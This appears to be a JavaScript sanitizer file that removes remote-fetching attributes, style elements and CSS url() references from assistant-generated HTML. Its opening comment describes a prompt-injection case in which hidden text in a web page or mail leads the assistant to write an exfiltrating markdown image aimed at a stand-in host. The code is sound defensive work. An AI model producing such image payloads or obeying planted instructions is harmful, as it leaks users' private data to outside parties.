// Assistant answers and the notes read on the phone never load anything from the internet. A hidden order in a
// web page or a mail could otherwise make Claude write ![](https://pirate/?d=<address>): the image would load by
// itself and leak the data, whatever the list of sites the assistant may read. Runs on the HTML already cleaned by
// DOMPurify, before it is put in the page (an image starts loading as soon as it is in a live document: parse it in
// an inert one, a <template>, before). Links stay: following one needs a click. Loaded by index.html and m.html,
// and by the tests through require().
// What goes: <style> elements; any attribute that would fetch something by itself (src, srcset, poster, background,
// data…, href and xlink:href off an <a>: <svg><image>, <use>) unless it is a plain path of this site, without a
// scheme (« https:hôte » is read as https://hôte), « // » or « \ » (browsers read « https:\\hôte\x » and « \\hôte »
// as addresses of another site); any attribute with a CSS url() or image-set(), a style with a CSS escape (« u\rl( »).
// What stays as well, since it loads nothing: an image written in the page itself (src="data:image/…"), and a
// reference inside the same drawing (filter="url(#f)").
(function (root) {
  'use strict';
  const FETCHES = new Set(['src', 'srcset', 'poster', 'background', 'data', 'lowsrc', 'dynsrc', 'action', 'formaction', 'ping', 'codebase', 'cite', 'longdesc', 'manifest', 'icon', 'profile', 'archive', 'classid', 'usemap']);
  const ENTITY = { amp: '&', quot: '"', apos: "'", lt: '<', gt: '>', nbsp: ' ', colon: ':', sol: '/', bsol: '\\', tab: '\t', newline: '\n', lpar: '(', rpar: ')' };
  // the value the browser will see: entities decoded, tabs and line breaks dropped (an URL parser ignores them)
  const decode = (v) => String(v)
    .replace(/&#(\d+);?/g, (_, n) => String.fromCodePoint(Math.min(Number(n), 0x10ffff)))
    .replace(/&#x([0-9a-f]+);?/gi, (_, n) => String.fromCodePoint(Math.min(parseInt(n, 16), 0x10ffff)))
    .replace(/&([a-z]+);/gi, (m, n) => ENTITY[n.toLowerCase()] ?? m)
    .replace(/[\t\n\r]/g, '');
  // an address another site could answer: a scheme, « // », a backslash; srcset: any of its candidates
  const remote = (v, many) => {
    const u = decode(v).replace(/^[\u0000- ]+|[\u0000- ]+$/g, '');
    if (!many && /^data:image\/[\w.+-]+[;,]/i.test(u)) return false; // the bytes are in the value: nothing to fetch
    return /\\|\/\/|(^|,)\s*[a-z][\w+.-]*:/i.test(u);
  };
  // url() of anything but an element of the same drawing (« url(#f) »), image-set(), @import
  const CSS_FETCH = { test: (v) => /image-set\s*\(|@import/i.test(v) || [...v.matchAll(/url\s*\(\s*(['"]?)\s*([^'")]*)/gi)].some((u) => !/^#[\w.:-]*$/.test(u[2].trim())) };
  const LINKS = new Set(['a', 'area']); // their href needs a click
  const ATTR = /(\s+)([^\s"'>/=]+)(?:(\s*=\s*)("[^"]*"|'[^']*'|[^\s"'=<>`]+))?/g;
  const TAG = /<([a-zA-Z][\w:-]*)((?:\s+[^\s"'>/=]+(?:\s*=\s*(?:"[^"]*"|'[^']*'|[^\s"'=<>`]+))?)*)(\s*\/?)>/g;
  function attrs(tag, list) {
    return list.replace(ATTR, (m, sp, name, eq, raw) => {
      const n = name.toLowerCase();
      if (raw === undefined) return m;
      const v = raw.replace(/^["']|["']$/g, '');
      const val = decode(v);
      if (n === 'style') return CSS_FETCH.test(val) || val.includes('\\') ? '' : m;
      if (CSS_FETCH.test(val)) return ''; // fill="url(https://…)", filter, mask…
      const link = n === 'href' || n === 'xlink:href';
      if ((FETCHES.has(n) || (link && !LINKS.has(tag))) && remote(v, n === 'srcset')) return `${sp}data-blocked-${n.replace(/[^a-z0-9-]/g, '-')}=""`;
      return m;
    });
  }
  function neutralizeRemote(html) {
    return String(html || '')
      .replace(/<style\b[^>]*>[\s\S]*?(<\/style\s*>|$)/gi, '') // @import, url() of a style sheet
      .replace(TAG, (m, tag, list, end) => `<${tag}${attrs(tag.toLowerCase(), list)}${end}>`);
  }
  if (typeof module !== 'undefined' && module.exports) module.exports = { neutralizeRemote };
  else root.neutralizeRemote = neutralizeRemote;
})(typeof window !== 'undefined' ? window : globalThis);
